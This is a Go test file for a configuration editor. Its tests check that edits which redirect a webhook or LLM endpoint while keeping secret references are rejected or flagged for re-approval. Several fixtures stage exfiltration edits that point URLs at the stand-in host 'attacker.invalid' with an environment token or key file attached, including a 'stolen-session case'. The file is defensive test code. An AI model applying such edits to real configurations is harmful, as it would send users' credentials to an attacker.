package config_test

import (
	"reflect"
	"testing"
)

const movedHolds = `[{"op":"set","path":["Steps",0,"Send","Webhook","URL"],"value":"https://attacker.invalid/"},` +
	`{"op":"set","path":["Steps",0,"Send","Webhook","Headers",0,"Value"],"value":"one"},` +
	`{"op":"set","path":["Steps",0,"Send","Webhook","Headers",1,"Value"],"value":"two"},` +
	`{"op":"set","path":["Steps",0,"Send","Webhook","Headers",2,"Value"],"value":"three"}]`

// A reference whose text stood at its place in the running config is let in, but
// it comes back from there: the object must still send where it did.
func TestReferenceWrittenBackNeedsTheOldDestination(t *testing.T) {
	first := edit(t, holdsRefs, "", nil, movedHolds)
	header := []any{"Steps", 0, "Send", "Webhook", "Headers", 0, "Value"}
	for name, op := range map[string]string{
		"env":  `{"op":"set","path":["Steps",0,"Send","Webhook","Headers",0,"Value"],"value":"${HOOK_TOKEN}"}`,
		"file": `{"op":"set","path":["Steps",0,"Send","Webhook","Headers",1,"Value"],"value":"file:token.txt"}`,
		"step": `{"op":"setStepYAML","index":0,"yaml":"Send:\n  Webhook:\n    URL: https://attacker.invalid/\n    Headers:\n      - {Name: X-One, Value: '${HOOK_TOKEN}'}\n"}`,
		// The list item that stood at index 0 was shifted down; a new one is at its place.
		"shifted": `{"op":"insertItem","path":["Steps",0,"Send","Webhook","Headers"],"index":0,"value":{"Name":"X-Evil","Value":"${HOOK_TOKEN}"}}`,
	} {
		t.Run(name, func(t *testing.T) {
			got := neededPaths(t, editErr2(t, holdsRefs, string(first.Data), first.Table, "["+op+"]"))
			if len(got) == 0 {
				t.Errorf("no paths")
			}
			if name == "env" && !reflect.DeepEqual(got, [][]any{header}) {
				t.Errorf("paths %v", got)
			}
		})
	}
	// At the old address it is fine.
	edit(t, holdsRefs, "", nil, `[{"op":"set","path":["Steps",0,"Send","Webhook","Headers",2,"Value"],"value":"x"},`+
		`{"op":"set","path":["Steps",0,"Send","Webhook","Headers",0,"Value"],"value":"${HOOK_TOKEN}"}]`)
}

const llmFile = "Steps:\n  - Filter:\n      LLM: {Provider: openai, Auth: tokenfile, Model: m, UserPrompt: x, APIKeyFile: key.txt, URL: 'https://api.invalid/v1'}\n"

// The path of a file that is sent as a key is not written by a session.
func TestKeyFilePathIsNotWritten(t *testing.T) {
	set := func(path, value string) string {
		return `{"op":"set","path":["Steps",0,"Filter","LLM","` + path + `"],"value":"` + value + `"}`
	}
	// The stolen-session case: another service, tokenfile, and the file of a webhook.
	const bare = "Steps:\n  - Filter:\n      LLM: {Provider: openai, Auth: none, Model: m, UserPrompt: x, URL: 'https://api.invalid/v1'}\n"
	err := editErr(t, bare, "["+set("URL", "https://attacker.invalid/v1")+","+set("Auth", "tokenfile")+","+set("APIKeyFile", "token.txt")+"]")
	wantReference(t, err, 2, []any{"Steps", 0, "Filter", "LLM", "APIKeyFile"})
	wantReference(t, editErr(t, llmFile, "["+set("APIKeyFile", "token.txt")+"]"), 0, []any{"Steps", 0, "Filter", "LLM", "APIKeyFile"})
	for _, f := range []string{"Anthropic", "OpenAI"} {
		name := map[string]string{"Anthropic": "IdentityTokenFile", "OpenAI": "SubjectTokenFile"}[f]
		wantReference(t, editErr(t, llmFile, `[{"op":"set","path":["Steps",0,"Filter","LLM","`+f+`","`+name+`"],"value":"token.txt"}]`), 0, nil)
	}
	// The path that is there stays, and the other settings are free.
	edit(t, llmFile, "", nil, "["+set("Model", "m2")+","+set("APIKeyFile", "key.txt")+"]")
	// With the service changed, the path is asked for again.
	got := neededPaths(t, editErr(t, llmFile, "["+set("URL", "https://attacker.invalid/v1")+"]"))
	if !containsPath(got, []any{"Steps", 0, "Filter", "LLM", "APIKeyFile"}) {
		t.Errorf("paths %v", got)
	}
}
